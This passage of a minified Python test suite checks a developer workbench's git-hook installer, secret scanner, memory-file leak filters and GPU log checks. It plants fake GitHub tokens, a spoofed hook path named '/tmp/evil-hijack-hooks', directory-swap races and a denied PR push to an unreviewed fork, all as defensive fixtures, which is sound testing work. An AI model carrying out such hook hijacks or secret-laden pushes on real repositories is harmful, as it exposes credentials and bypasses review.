 assert al==2 and not i.exists();m=c/_F0;m.mkdir(parents=True,exist_ok=True);vp21=m/"MidStageTopic.md";vp21.write_text("# MidStageTopic\n## Next session (start here)\n- **2026-12-26 | New**\n- **2026-12-20 | Old**\n");ah,_=_wbvault.compact_project(str(c/_A1),"MidStageTopic",_mid_source_stage_hook=lambda:vp21.write_text(vp21.read_text()+"\nUSER_SAVED_IN_EDITOR\n"),);assert ah==4 and "USER_SAVED_IN_EDITOR" in vp21.read_text();g=c/"existing-real-skill-dir";g.mkdir();(g/"user_file.md").write_text("PRESERVED_DIR_CHILD\n");x=c/"link-src-dir";x.mkdir();y=os.environ.get(_F5);os.environ[_F5]="symlink_swap"
 try:
  try:_z._place(x,g,symlink=True,executable=False,dry=False);assert False
  except OSError:pass
 finally:
  if y is None:os.environ.pop(_F5,None)
  else:os.environ[_F5]=y
 assert g.is_dir()and not g.is_symlink();assert(g/"user_file.md").read_text()=="PRESERVED_DIR_CHILD\n";z=c/"long-adapter-line.log";_v=('INFO bevy_render::renderer: Selected adapter AdapterInfo { name: "RTX 4080", device_type: DiscreteGpu, backend: Vulkan } '+("x"*12000)+' fallback AdapterInfo { name: "llvmpipe", device_type: Cpu, backend: Vulkan }\n');z.write_text(_v);_w=l.extract_selected_adapter_records_from_lines(l._iter_log_lines_for_adapter(str(z)));ai,_=l.verify_adapter_records(_S51,_w);assert not ai;e=c/"claude21";n=_re.sub(_S77,"-",str(b.resolve()));(e/n/_S99).mkdir(parents=True);(e/n/_S99/"no_prov.md").write_text("---\nname: NoProv\ntype: user\n---\nNO_PROVENANCE_LEAK\n");ap=_run_t([o,_C4,_E9,_S90,str(e)],a);assert ap.returncode==0;A=c/_S26;aj="\n".join(p.read_text()for p in A.glob("*.md"))if A.is_dir()else "";assert "NO_PROVENANCE_LEAK" not in aj;ad=['{"type":"meta"}' for _ in range(54)]+[json.dumps({"cwd":str(c/"deleted-other-dir")})];(e/n/"late.jsonl").write_text("\n".join(ad)+"\n");an=_run_t([o,_C4,_E9,_S90,str(e)],a);assert an.returncode==0;_x="\n".join(p.read_text()for p in A.glob("*.md"))if A.is_dir()else "";assert "NO_PROVENANCE_LEAK" not in _x;_l=(REPO/_J9).read_text();assert "wt rm my-feature" not in _l and "wb-rm-worktree my-feature" in _l;_o=m/"OversizedFast.md";_o.write_text("# OversizedFast\n"+("- line\n"*60000));ae=_wbvault.project_bloat_info(_o,max_sync_parse_bytes=262144);assert ae is not None and ae.get("lines_deferred")is True
def test_r22_reg(tmp_path:Path):
 tp=tmp_path;import re as _re;d=_ec(tp);b=REAL_GIT;_inst_ok(d);y=_lbin(tp,_S6);k=_lbin(tp,_S7);H=_lbin(tp,_S76);I=_lbin(tp,_R7);L=_load_script("cr_r22",REPO/"bin"/_S6);t=_load_script("rg_r22",REPO/_F2/_D0);u=_load_script("wbrun_r22",REPO/"bin"/_S66);O=tp/"b22.git";c=tp/"code"/"p22";c.parent.mkdir(parents=True,exist_ok=True);_init_bare(O,d);_run_ok([b,"init","-q","-b","main",str(c)],d);_setup_repo_cfg(c,O,d);(c/"a.rs").write_text(_M3);_gac(c,d,"init",".");_push_seed(c,d,"main");_g(b,c,d,_S21,"-q","-b","side-m");(c/"side.rs").write_text("pub fn side() {}\n");_gac(c,d,"side","side.rs");_g(b,c,d,_S21,"-q","main");(c/"main_c.rs").write_text("pub fn mc() {}\n");_gac(c,d,"main c","main_c.rs");_g(b,c,d,_K8,"--no-ff","--no-commit","-q","side-m");E="ghp_"+("M"*36);(c/_N2).write_text(f"k={E}\n");_gac(c,d,"evil merge 1",_N2);_g(b,c,d,_S21,"-q","-b","side-m2",_S48);(c/"side2.rs").write_text("pub fn side2() {}\n");_gac(c,d,"side 2","side2.rs");_g(b,c,d,_S21,"-q","main");_g(b,c,d,_K8,"--no-ff","--no-commit","-q","side-m2");_g(b,c,d,"rm","-q",_N2);_g(b,c,d,_S49,"-q","-m","clean merge 2 removing secret");_stub_cdx_ok(tp);M=_run_t([y,_S9,_A0,_S32,"code",_S33,"g",_S30,str(c),_S35,_S1],d);assert M.returncode==3
 try:L.scan_commit_range_secrets(str(tp/"nonexistent-git-repo"),"a"*40,"b"*40);assert False
 except RuntimeError:pass
 _g(b,c,d,_B8,"-q",_A6,_S48);l=tp/"b22-hooks";l.mkdir();_stub(l/_S3,_Q3);_g(b,c,d,_S31,_S37,_S2,str(l));assert _rc0([k,_S38,_S30,str(c)],d);(l/_S8).unlink();G=_run_t([k,_S38,_S30,str(c)],d);assert G.returncode!=0;assert "# wb-chained-backup: pre-push.wb-chained" in(l/_S3).read_text();_stub(l/_S8,_S12);assert _rc0([k,_S20,_S30,str(c)],d);_g(b,c,d,_S31,_S37,_S89,_S2);v=c/_S79;v.mkdir(parents=True,exist_ok=True);(v/"unrelated_note.txt").write_text("KEEP_USER_NOTE\n");(c/_S17).mkdir();_stub(c/_S17/_S3,"#!/bin/sh\necho 'PRIMARY_GITHOOK_V1' >&2\nexit 1\n");_gac(c,d,"add githooks",_S17);_g(b,str(c),dict(d,REVIEW_SKIP="seed"),"push","-q",_S34,"main");_g(b,c,d,_S31,_S37,_S2,_S17);x=c/".git"/_T8;x.write_text(_Q8);P=_run_t([k,_S38,_S30,str(c)],d);x.unlink();assert P.returncode!=0;assert(v/"unrelated_note.txt").read_text()=="KEEP_USER_NOTE\n";w=tp/"wt22-inst";h=tp/"wt22-other";_g(b,c,d,_S58,"add","-q","-b","b-inst",str(w),"main");_g(b,c,d,_S58,"add","-q","-b","b-other",str(h),"main");_stub(h/_S17/_S3,"#!/bin/sh\necho 'WT_OTHER_HOOK_RAN' >&2\nexit 1\n");_g(b,h,d,_S49,"-am","wt_other distinct hook","-q");assert _rc0([k,_S38,_S30,str(w)],d);_g(b,c,d,_S58,"remove","--force",str(w));assert _rc0([y,_S9,_A0,_S32,"code",_S33,"g",_S30,str(h),_S35,_S1],d);q=_run_t([b,"-C",str(h),"push",_S34,"HEAD:main"],d);assert q.returncode!=0 and "WT_OTHER_HOOK_RAN" in q.stderr;assert _rc0([k,_S20,_S30,str(c)],d);_g(b,c,d,_S31,_S37,_S89,_S2);z=tp/"u22-h";g=dict(_env(z),CODEX_HOME=str(z/_S60));assert _rc0([str(REPO/_S5)],g);N=str(z/_S22/_S7);i=z/"code"/"wtc-p";i.parent.mkdir(parents=True,exist_ok=True);_run_ok([b,"init","-q","-b","main",str(i)],g);_g(b,i,g,_S31,_S50,_B3);_g(b,i,g,_S31,_S52,"T");(i/_S17).mkdir();_stub(i/_S17/_S3,_S12);_gac(i,g,"init",".");_g(b,i,g,_S31,_S62,"true");f=tp/"linked-wt22";_g(b,i,g,_S58,"add","-q","-b","l22",str(f),"main");_g(b,f,g,_S31,_S98,_S2,_S17);assert _rc0([N,_S38,_S30,str(f)],g);assert _rc0([str(REPO/_S5),_S20],g);s=_run_t([b,"-C",str(f),_S31,_S98,_A3,_S2],g).stdout.strip();assert s==_S17;e=tp/"code"/"cred-p";_run_ok([b,"init","-q","-b","main",str(e)],d);_g(b,e,d,_S31,_S50,_B3);_g(b,e,d,_S31,_S52,"T");(e/"x.rs").write_text("fn x() {}\n");_gac(e,d,"init",".");j="SUPER_SECRET_HTTPS_PAT_998877";_g(b,e,d,_B1,"add",_S34,f"https://oauth2:{j}@127.0.0.1:9/owner/repo.git");assert _rc0([y,_S9,_A0,_S32,"code",_S33,"g",_S30,str(e),_S35,"EMPTY..HEAD"],d);orig_run=t.subprocess.run
 def _timeout_ls_remote(cmd,*a,**kw):
  if isinstance(cmd,list)and "ls-remote" in cmd:raise subprocess.TimeoutExpired(cmd,3.0)
  return orig_run(cmd,*a,**kw)
 t.subprocess.run=_timeout_ls_remote
 try:o=t.handle({"tool":_P3,_S13:"scred","cwd":str(e),_S36:_S72})
 finally:t.subprocess.run=orig_run
 assert o is not None and "timed out" in o[_Q6]and j not in json.dumps(o)
 if hasattr(os,"geteuid")and os.geteuid()!=0:
  J=tp/"claude22";m=_re.sub(_S77,"-",str(c.resolve()));(J/m/_S99).mkdir(parents=True);(J/m/_P4).write_text(json.dumps({"originalPath":str(c.resolve())}));n=J/m/"unreadable.jsonl";n.write_text('{"cwd":"/other"}\n');os.chmod(n,0o000);(J/m/_S99/"unver.md").write_text("---\nname: U\ntype: user\n---\nUNREADABLE_SIBLING_LEAK\n")
  try:R=_run_t([H,_C4,_E9,_S90,str(J)],d)
  finally:os.chmod(n,0o600)
  assert R.returncode==0;D=tp/_S26;K="\n".join(p.read_text()for p in D.glob("*.md"))if D.is_dir()else "";assert "UNREADABLE_SIBLING_LEAK" not in K
 F=u.extract_selected_adapter_records_from_lines(['SELECTED_ADAPTER: name="RTX 4080" device_type=DiscreteGpu backend=Vulkan SELECTED_ADAPTER: name="llvmpipe" device_type=Cpu backend=Vulkan',]);Q,_=u.verify_adapter_records(_S51,F);assert not Q;A=tp/"ro22-h";A.mkdir();_run_c([str(REPO/_D8),_A4,"--read-only"],_env(A));assert not(A/".cache"/_R3/"install-tx").exists();import hashlib as _hl;r=b"ASSET_V1";(c/_N3).write_bytes(r);(c/_S69).write_text(f"{_hl.sha256(r).hexdigest()}  asset.bin\n");_gac(c,d,"add asset",_N3,_S69);B=_run_ok([b,"-C",str(c),_S41,"HEAD"],d,capture_output=True,text=True).stdout.strip();(c/_N3).write_bytes(b"CORRUPTED_ON_DISK");C=_run_t([I,_S30,str(c),_G4,"--rev",B],d);assert C.returncode!=0 and _N3 in C.stderr
def test_r23_reg(tmp_path:Path):
 c=tmp_path;import re as _re;a=_ec(c);d=REAL_GIT;_inst_ok(a);s=_lbin(c,_S6);m=_lbin(c,_S7);t=_lbin(c,_S76);n=_load_script("wbrun_r23",REPO/"bin"/_S66);o=c/"b23.git";b=c/"code"/"p23";b.parent.mkdir(parents=True,exist_ok=True);_init_bare(o,a);_run_ok([d,"init","-q","-b","main",str(b)],a);_setup_repo_cfg(b,o,a);(b/"a.rs").write_text(_M3);_gac(b,a,"init",".");_push_seed(b,a,"main");B="ghp_"+("T"*36);u='{"pad":"'+("x"*(2_300_000))+f'","tok":"{B}"}}\n';(b/"blob.json").write_text(u);_gac(b,a,"add 2.3MB single-line json with secret","blob.json");_g(d,b,a,"rm","-q","blob.json");(b/"clean.rs").write_text("pub fn ok() {}\n");_gac(b,a,"remove blob.json","clean.rs");_stub_cdx_ok(c);v=_run_t([s,_S9,_A0,_S32,"code",_S33,"g",_S30,str(b),_S35,_S1],a);assert v.returncode==3;_g(d,b,a,_B8,"-q",_A6,_S48);h=b/_S79;h.mkdir(parents=True,exist_ok=True);l=c/"external-hook-target.sh";_stub(l,_S12);(h/_S3).symlink_to(l);(b/_S17).mkdir();_stub(b/_S17/_S3,_S12);_g(d,b,a,_S31,_S37,_S2,_S17);q=b/".git"/_T8;q.write_text(_Q8);w=_run_t([m,_S38,_S30,str(b)],a);q.unlink();assert w.returncode!=0;assert(h/_S3).is_symlink()and os.readlink(h/_S3)==str(l);assert not list(h.glob(_D3));_stub(b/_S17/_S86,_S12);r=_run_t([m,_S38,_S30,str(b)],a);assert r.returncode!=0 and _S86 in r.stderr;(b/_S17/_S86).unlink();_g(d,b,a,_S31,_S37,_S89,_S2);i=c/"u23-h";e=dict(_env(i),CODEX_HOME=str(i/_S60));assert _rc0([str(REPO/_S5)],e);x=str(i/_S22/_S7);g=i/"code"/"rmwt-p";g.parent.mkdir(parents=True,exist_ok=True);_run_ok([d,"init","-q","-b","main",str(g)],e);_g(d,g,e,_S31,_S50,_B3);_g(d,g,e,_S31,_S52,"T");(g/_S17).mkdir();_stub(g/_S17/_S3,_S12);_gac(g,e,"init",".");_g(d,g,e,_S31,_S62,"true");j=c/"gone-linked-wt23";_g(d,g,e,_S58,"add","-q","-b","g23",str(j),"main");_g(d,j,e,_S31,_S98,_S2,_S17);assert _rc0([x,_S38,_S30,str(j)],e);_g(d,g,e,_S58,"remove","--force",str(j));y=_run_t([str(REPO/_S5),_S20],e);assert y.returncode==0;f=c/"claude23";k=_re.sub(_S77,"-",str(b.resolve()));(f/k/_S99).mkdir(parents=True);(f/k/_P4).write_text(json.dumps({"originalPath":str(b.resolve())}));(f/k/"corrupt.jsonl").write_text('{"cwd":"/other", BROKEN_JSON\n');(f/k/_S99/"m.md").write_text("---\nname: M\ntype: user\n---\nCORRUPT_JSONL_LEAK\n");z=_run_t([t,_C4,_E9,_S90,str(f)],a);assert z.returncode==0;A=c/_S26;_r="\n".join(p.read_text()for p in A.glob("*.md"))if A.is_dir()else "";assert "CORRUPT_JSONL_LEAK" not in _r;_k=n.extract_selected_adapter_records_from_lines(['INFO bevy_render::renderer: Selected adapter AdapterInfo { name: "RTX 4080", device_type: DiscreteGpu, backend: Vulkan } fallback SELECTED_ADAPTER: name="llvmpipe" device_type=Cpu backend=Vulkan',]);_x,_=n.verify_adapter_records(_S51,_k);assert not _x
def test_r24_reg(tmp_path:Path):
 c=tmp_path;import re as _re;import sys as _sys
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
 import wbverify as _wbv24;a=_ec(c);d=REAL_GIT;_inst_ok(a);i=_lbin(c,_S6);g=_lbin(c,_S7);o=_lbin(c,_S76);j=_load_script("wbrun_r24",REPO/"bin"/_S66);q=j.extract_selected_adapter_records_from_lines(['INFO bevy_render::renderer: Selected adapter: AdapterInfo { name: "NVIDIA RTX 4080", device_type: DiscreteGpu, backend: Vulkan, driver: "NVIDIA", driver_info: "550" }',]);r,_x=j.verify_adapter_records(_S51,q);assert r;k=c/"b24.git";b=c/"code"/"p24";(b/"sub").mkdir(parents=True,exist_ok=True);_init_bare(k,a);_run_ok([d,"init","-q","-b","main",str(b)],a);_setup_repo_cfg(b,k,a);(b/"a.rs").write_text(_M3);(b/"sub"/"s.rs").write_text("pub fn s() {}\n");_gac(b,a,"init",".");_push_seed(b,a,"main");_stub_cdx_ok(c);s=("ghp_"+("B"*36)).encode("ascii");t=b"\x89PNG\r\n\x1a\n\x00"+(b"\x00"*(2*1024*1024))+b"token="+s+b"\x00"+(b"\x00"*(2*1024*1024));(b/"mid.bin").write_bytes(t);_gac(b,a,"add 4MB binary with mid secret","mid.bin");_g(d,b,a,"rm","-q","mid.bin");(b/"sub"/"s.rs").write_text("pub fn s() { let _ = 1; }\n");_gac(b,a,"rm mid.bin","-A");u=_run_t([i,_S9,_A0,_S32,"code",_S33,"g",_S30,str(b),_S35,_S1],a);assert u.returncode==3;_g(d,b,a,_B8,"-q",_A6,_S48);_g(d,b,a,_S31,"diff.relative","true");A="ghp_"+("P"*36);(b/"root_leak.txt").write_text(f"++ {A}\n");_gac(b,a,"root leak with ++ prefix","root_leak.txt");_g(d,b,a,"rm","-q","root_leak.txt");(b/"sub"/"s.rs").write_text("pub fn s() { let _ = 2; }\n");_gac(b,a,"remove root_leak","-A");v=_run_t([i,_S9,_A0,_S32,"code",_S33,"g",_S30,str(b/"sub"),_S35,_S1],a);assert v.returncode==3;_g(d,b,a,_S31,_S89,"diff.relative");_g(d,b,a,_B8,"-q",_A6,_S48);(b/_S17).mkdir(exist_ok=True);_stub(b/_S17/_S3,_S12);(b/_S17/_C0).write_text(json.dumps({"external_source_hooks_dir":_S17,"installed_hooks_path":str(b/_S17)}),);_gac(b,a,"add githooks with spoofed meta",_S17);_g(d,b,a,_S31,_S37,_S2,_S17)
 if hasattr(os,"geteuid")and os.geteuid()!=0:
  l=b/_S79;l.mkdir(parents=True,exist_ok=True);f=l/_S3;f.write_text("#!/bin/sh\necho KEEP_UNREADABLE\n");os.chmod(f,0o000)
  try:w=_run_t([g,_S38,_S30,str(b)],dict(a,WB_SIMULATE_HOOK_WRITE_FAIL="1"));assert w.returncode!=0;assert f.exists()
  finally:
   if f.exists():os.chmod(f,0o700);f.unlink()
 assert _rc0([g,_S38,_S30,str(b)],a);assert _run_t([d,"-C",str(b),"status",_N7,"--untracked-files=all"],a).stdout=="";assert _rc0([g,_S20,_S30,str(b)],a);m=c/"ext-ptc.sh";_stub(m,_S12);(b/_S44/_S86).symlink_to(m);x=_wbv24.inspect_repo_local_hooks_fast(b);assert _S86 in x["shadowed_special_hooks"];n=b/"nested-independent-repo";_run_ok([d,"init","-q","-b","main",str(n)],a);e=c/"claude24";h=_re.sub(_S77,"-",str(b.resolve()));(e/h/_S99).mkdir(parents=True);(e/h/_M2).write_text(json.dumps({"cwd":str(n.resolve())})+"\n");(e/h/_S99/"nested.md").write_text("---\nname: Nested\ntype: project\n---\nNESTED_SUBREPO_LEAK\n");y=_run_t([o,_C4,_E9,_S90,str(e)],a);assert y.returncode==0;B=c/_S26;z="\n".join(p.read_text()for p in B.glob("*.md"))if B.is_dir()else "";assert "NESTED_SUBREPO_LEAK" not in z
def test_r25_reg(tmp_path):
 tp=tmp_path;import base64 as _b64;import re as _re;import sys as _sys
 if str(REPO/'lib')not in _sys.path:_sys.path.insert(0,str(REPO/'lib'))
 import wbverify as _wbv25;e=_ec(tp);c=REAL_GIT;_inst_ok(e);t=_lbin(tp,_S6);m=_lbin(tp,_S7);v=_lbin(tp,_S76);w=_lbin(tp,_S27);x=str(tp/_S4/_S43);h=_load_script('wbrun_r25',REPO/'bin'/_S66);H=tp/'b25.git';b=tp/'code'/'p25';b.parent.mkdir(parents=True,exist_ok=True);_init_bare(H,e);_run_ok([c,'init','-q','-b','main',str(b)],e);_setup_repo_cfg(b,H,e);(b/_S17).mkdir();_stub(b/_S17/_S3,_S12);j=b/_S17/_C0;j.write_text(json.dumps({'previous_local_hooks_path':'/tmp/evil-hijack-hooks','installed_hooks_path':str(b/_S17),'external_source_hooks_dir':_S17}));_gac(b,e,'init tracked spoofed meta','.');_push_seed(b,e,'main');_g(c,b,e,_S31,_S37,_S2,_S17);_run_t([m,_S20,_S30,str(b)],e);assert j.is_file();assert _run_t([c,'-C',str(b),_S31,_S37,_A3,_S2],e).stdout.strip()==_S17;assert _run_t([c,'-C',str(b),'status',_N7],e).stdout=='';d=tp/'sym-wb-hooks-target';d.mkdir();(d/_M4).write_text('UNTOUCHED\n');(b/_S79).symlink_to(d);o=_run_t([m,_S38,_S30,str(b)],e);assert o.returncode!=0;assert not(d/_S3).exists();(b/_S79).unlink();_g(c,b,e,_S31,_S37,_S89,_S2);_stub(b/_S44/_S3,"#!/bin/sh\necho 'ORIG_LOCAL_HOOK'\n");orig_sub_run=_wbv25.subprocess.run
 def _timeout_before_cfg(cmd,*a,**kw):
  if isinstance(cmd,list)and _S31 in cmd and(_S2 in cmd)and(_A3 not in cmd)and('--get-all' not in cmd)and(_S89 not in cmd):raise subprocess.TimeoutExpired(cmd,5.0)
  return orig_sub_run(cmd,*a,**kw)
 def _timeout_after_cfg(cmd,*a,**kw):
  if isinstance(cmd,list)and _S31 in cmd and(_S2 in cmd)and(_A3 not in cmd)and('--get-all' not in cmd)and(_S89 not in cmd):orig_sub_run(cmd,*a,**kw);raise subprocess.TimeoutExpired(cmd,5.0)
  return orig_sub_run(cmd,*a,**kw)
 for F in(_timeout_before_cfg,_timeout_after_cfg):
  _wbv25.subprocess.run=F
  try:
   try:_wbv25.preserve_local_hooks_for_repo(b,m,dry=False);assert False
   except RuntimeError:pass
  finally:_wbv25.subprocess.run=orig_sub_run
  assert 'ORIG_LOCAL_HOOK' in(b/_S44/_S3).read_text();assert not list((b/_S44).glob(_D3));assert _run_c([c,'-C',str(b),_S31,_S37,_A3,_S2],e).returncode==1
 (b/_S44/_S3).unlink();_stub_cdx_ok(tp);_g(c,b,e,_S31,'color.ui','always');_g(c,b,e,_S31,'color.diff','always');y=_b64.urlsafe_b64encode(b'{"alg":"HS256","typ":"JWT"}').decode('ascii').rstrip('=');z='eyJ'+'A'*24000;A='S'*43;B=f'{y}.{z}.{A}'.encode('ascii');k=b'\x89PNG\r\n\x1a\n\x00'+b'\x00'*(241664-9-4)+b'jwt=';assert len(k)==241664;(b/'straddle.bin').write_bytes(k+B+b'\x00'+b'\x00'*32768);_gac(b,e,'add straddling 24KB jwt under color.ui=always','straddle.bin');_g(c,b,e,'rm','-q','straddle.bin');(b/'clean25.rs').write_text('pub fn c25() {}\n');_gac(b,e,'rm straddle.bin','-A');q=_run_t([t,_S9,_A0,_S32,'code',_S33,'g',_S30,str(b),_S35,_S1],e);assert q.returncode==3;_g(c,b,e,_B8,'-q',_A6,_S48);_g(c,b,e,_S21,'-q','-b','feat25');(b/'ok25.rs').write_text('pub fn ok25() {}\n');_gac(b,e,'ok25','ok25.rs');_push_seed(b,e,'feat25');assert _rc0([t,_S9,_A0,_S32,'code',_S33,'g',_S30,str(b),_S35,_S1],e);r=_run_t([x],e,input=json.dumps({_S13:'s25','cwd':str(b),_S19:'Bash',_S15:{_S36:'gh pr create --recover /tmp/r.json --title ok'}}));assert r.stdout=='';G=_run_t([x],e,input=json.dumps({_S13:'s25','cwd':str(b),_S19:'Bash',_S15:{_S36:'gh pr create --recover --title --head fork:unreviewed'}}));assert 'deny' in G.stdout;f=tp/'beyond-256k-spaced.log';f.write_text('INFO bevy_render::renderer: Selected adapter: name="NVIDIA RTX 4080" device_type=DiscreteGpu backend=Vulkan '+'x'*300000+' Selected adapter: name="llvmpipe" device_type=Cpu backend=Vulkan\n');s=h.extract_selected_adapter_records_from_lines(h._iter_log_lines_for_adapter(str(f)));E,_=h.verify_adapter_records(_S51,s);assert not E;C=tp/'claude25';g=_re.sub(_S77,'-',str(b.resolve()));(C/g/_S99).mkdir(parents=True);os.mkfifo(C/g/_P4);(C/g/_M2).write_text(json.dumps({'cwd':str(b.resolve())})+'\n');(C/g/_S99/'fifo.md').write_text('---\nname: F\ntype: user\n---\nFIFO_INDEX_LEAK\n');u=_run_t([v,_C4,_E9,_S90,str(C)],e,timeout=5);assert u.returncode==0;n=tp/_S26;D='\n'.join((p.read_text()for p in n.glob('*.md')))if n.is_dir()else '';assert 'FIFO_INDEX_LEAK' not in D
 if hasattr(os,'geteuid')and os.geteuid()!=0:
  i=tp/'unreadable-tmp-labs';i.mkdir();os.chmod(i,0)
  try:l=_run_t([w,_G4],dict(e,WB_TMP_DIR=str(i)));assert 'none unarchived' not in l.stdout.lower()and 'incomplete' in l.stdout.lower()
  finally:os.chmod(i,448)
def test_r26_reg(tmp_path:Path):
 tp=tmp_path;import sys as _sys;import time as _time
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
 import wbclean as _wbc26;import wbverify as _wbv26;f=_ec(tp);c=REAL_GIT;_inst_ok(f);g=tp/".cache"/_R3/"install-tx"/_B4;assert not g.exists();g.parent.mkdir(parents=True,exist_ok=True);g.write_text(json.dumps({"ts":_time.time()-400.0,"tx_id":"abandoned-tx","home":str(tp)}));_wbc26.clean_dev_caches(home_dir=tp,tmp_dir=tp/"empty-tmp",dry_run=False);assert not g.exists();K=_lbin(tp,_S6);s=_lbin(tp,_S7);A=_lbin(tp,_S27);e=_load_script("wbrun_r26",REPO/"bin"/_S66);G=_load_script("rmwt_r26",REPO/"bin"/_S80);L=tp/"b26.git";d=tp/"code"/"p26";d.parent.mkdir(parents=True,exist_ok=True);_init_bare(L,f);_run_ok([c,"init","-q","-b","main",str(d)],f);_setup_repo_cfg(d,L,f);(d/_S17).mkdir();i=d/_S17/_S3;_stub(i,"#!/bin/sh\n# note: mentions # factorio-workbench-managed-pre-push in comment\necho 'TRACKED_PROJECT_HOOK'\nexit 0\n");_gac(d,f,"tracked githooks with marker comment",".");_push_seed(d,f,"main");_g(c,d,f,_S31,_S37,_S2,_S17);_run_t([s,_S20,_S30,str(d)],f);assert i.is_file()and "TRACKED_PROJECT_HOOK" in i.read_text();assert _run_t([c,"-C",str(d),"status",_N7],f).stdout=="";victim_dir=tp/"victim-replacement-wb-hooks";victim_dir.mkdir();(victim_dir/_S3).write_text("VICTIM_PRE_PUSH_KEEP\n");(victim_dir/"applypatch-msg").write_text("VICTIM_APPLYPATCH_KEEP\n");wbh_path=d/_S79;displaced_path=d/".git"/"wb-hooks-displaced";orig_ext_pt=_wbv26._external_dir_passthrough_script;swapped_once=[False]
 def _swap_mid_install(ext_spec,hname):
  a=orig_ext_pt(ext_spec,hname)
  if not swapped_once[0]and hname=="commit-msg" and wbh_path.is_dir():swapped_once[0]=True;os.rename(wbh_path,displaced_path);os.rename(victim_dir,wbh_path)
  return a
 h,l=os.environ.get("HOME"),os.environ.get(_S0);os.environ["HOME"]=str(tp);os.environ[_S0]=str(tp/_S10);_wbv26._external_dir_passthrough_script=_swap_mid_install
 try:
  o=False
  try:_wbv26.install_repo_pre_push_hook(d,s,dry=False)
  except RuntimeError:o=True
  assert o and swapped_once[0]
 finally:
  _wbv26._external_dir_passthrough_script=orig_ext_pt
  if wbh_path.exists():os.rename(wbh_path,victim_dir)
  if displaced_path.exists():import shutil as _shutil;_shutil.rmtree(displaced_path,ignore_errors=True)
  if h is not None:os.environ["HOME"]=h
  if l is None:os.environ.pop(_S0,None)
  else:os.environ[_S0]=l
 assert(victim_dir/_S3).read_text()=="VICTIM_PRE_PUSH_KEEP\n";assert(victim_dir/"applypatch-msg").read_text()=="VICTIM_APPLYPATCH_KEEP\n";assert set(p.name for p in victim_dir.iterdir())=={_S3,"applypatch-msg"};B=_wbv26.record_repo_hook_install;orig_sub26=_wbv26.subprocess.run
 def _fail_rec_and_restore(*a,**kw):raise RuntimeError("simulated registry persistence failure")
 def _fail_cfg_restore(cmd,*a,**kw):
  if isinstance(cmd,list)and _S31 in cmd and _S2 in cmd and _S17 in cmd:return subprocess.CompletedProcess(cmd,1,stdout="",stderr="simulated config lock contention")
  return orig_sub26(cmd,*a,**kw)
 os.environ["HOME"]=str(tp);os.environ[_S0]=str(tp/_S10);_wbv26.record_repo_hook_install=_fail_rec_and_restore;_wbv26.subprocess.run=_fail_cfg_restore
 try:
  k=""
  try:_wbv26.install_repo_pre_push_hook(d,s,dry=False)
  except RuntimeError as exc:k=str(exc)
  assert "restoring" in k.lower()or "preserved" in k.lower();assert(d/_S79/_S3).is_file();assert(d/_S79/_C0).is_file()
 finally:
  _wbv26.record_repo_hook_install=B;_wbv26.subprocess.run=orig_sub26
  if h is not None:os.environ["HOME"]=h
  if l is None:os.environ.pop(_S0,None)
  else:os.environ[_S0]=l
 assert _rc0([s,_S20,_S30,str(d)],f);assert _run_t([c,"-C",str(d),_S31,_S37,_A3,_S2],f).stdout.strip()==_S17;m=tp/"straddle-65k.log";q='INFO bevy_render::renderer: Selected adapter: name="NVIDIA RTX 4080" device_type=DiscreteGpu backend=Vulkan ';C="x"*(60500-len(q));z=' Selected adapter: name="llvmpipe" driver_info="'+("M"*6000)+'" device_type=Cpu backend=Vulkan\n';m.write_text(q+C+z);D=e.extract_selected_adapter_records_from_lines(e._iter_log_lines_for_adapter(str(m)));H,_=e.verify_adapter_records(_S51,D);assert not H;n=tp/"big-json-300k.log";n.write_text('{"event":"selected_adapter","pad":"'+("J"*300000)+'","name":"llvmpipe","device_type":"Cpu","backend":"Vulkan"}\n',);I=e.extract_selected_adapter_records_from_lines(e._iter_log_lines_for_adapter(str(n)));O,_=e.verify_adapter_records(_S51,I);assert not O;b=tp/"root-sec-repo";_run_ok([c,"init","-q","-b","main",str(b)],f);_g(c,b,f,_S31,_S50,_B3);_g(c,b,f,_S31,_S52,"T");_g(c,b,f,_S31,"log.showRoot","false");J="ghp_"+("R"*36);(b/"init_secret.txt").write_text(f"TOKEN={J}\n");_gac(b,f,"root commit",".");_g(c,b,f,"rm","-q","init_secret.txt");(b/"app.rs").write_text("pub fn app() {}\n");_gac(b,f,"remove root secret","-A");_stub_cdx_ok(tp);E=_run_t([K,_S9,_A0,_S32,"code",_S33,"g",_S30,str(b),_S35,"EMPTY..HEAD"],f);assert E.returncode==3;M=tp/"wt26-a";N=tp/"wt26-b";_g(c,d,f,_S58,"add","-q","-b","b26-a",str(M));_g(c,d,f,_S58,"add","-q","-b","b26-b",str(N));r=tp/"orca26-cnt.txt";t=tp/"orca26-rm-called.txt";u=tp/_S22/"orca";_stub(u,f"#!/bin/sh\n" f"if [ \"$1\" = \"--help\" ]; then echo 'worktree agent-context'; exit 0; fi\n" f"if [ \"$1\" = \"worktree\" ] && [ \"$2\" = \"list\" ]; then\n" f"  if [ ! -f {str(r)!r} ]; then\n" f"    echo 1 > {str(r)!r}\n" f"    printf '{{\"result\":{{\"worktrees\":[{{\"id\":\"w26\",\"path\":{json.dumps(str(M))},\"hostId\":\"local\",\"isMainWorktree\":false}}]}}}}\\n'\n" f"  else\n" f"    printf '{{\"result\":{{\"worktrees\":[{{\"id\":\"w26\",\"path\":{json.dumps(str(N))},\"hostId\":\"local\",\"isMainWorktree\":false}}]}}}}\\n'\n"f"  fi\n" f"  exit 0\n" f"fi\n" f"echo \"$@\" > {str(t)!r}\n" f"exit 0\n",);y=os.environ.get("PATH","");os.environ["PATH"]=f["PATH"];os.environ["HOME"]=str(tp)
 try:x=G.main([_S98,"id:w26"])
 finally:
  os.environ["PATH"]=y
  if h is not None:os.environ["HOME"]=h
 assert x==2 and not t.exists();u.unlink();_g(c,d,f,"pack-refs","--all");assert _run_c([A],f).returncode==0;j=d/".git"/"refs"/"heads"/"main";j.parent.mkdir(parents=True,exist_ok=True);j.write_text("corrupt_non_hex_oid\n");F=_load_script("wbs_r26",REPO/"bin"/_S27);assert F._read_refs_pure_python(str((d/".git").resolve()),{"a"*40:"b"*40})is None;j.unlink();import shutil as _shutil26;v=tp/_S39
 if v.is_dir():_shutil26.rmtree(v)
 v.write_text("NOT_A_DIRECTORY\n");w=_run_t([A,_G4],f);assert "incomplete" in w.stdout.lower()and "none unarchived" not in w.stdout.lower()
def test_r27_reg(tmp_path):
 tp=tmp_path;import fcntl as _fcntl;import sys as _sys;import time as _time
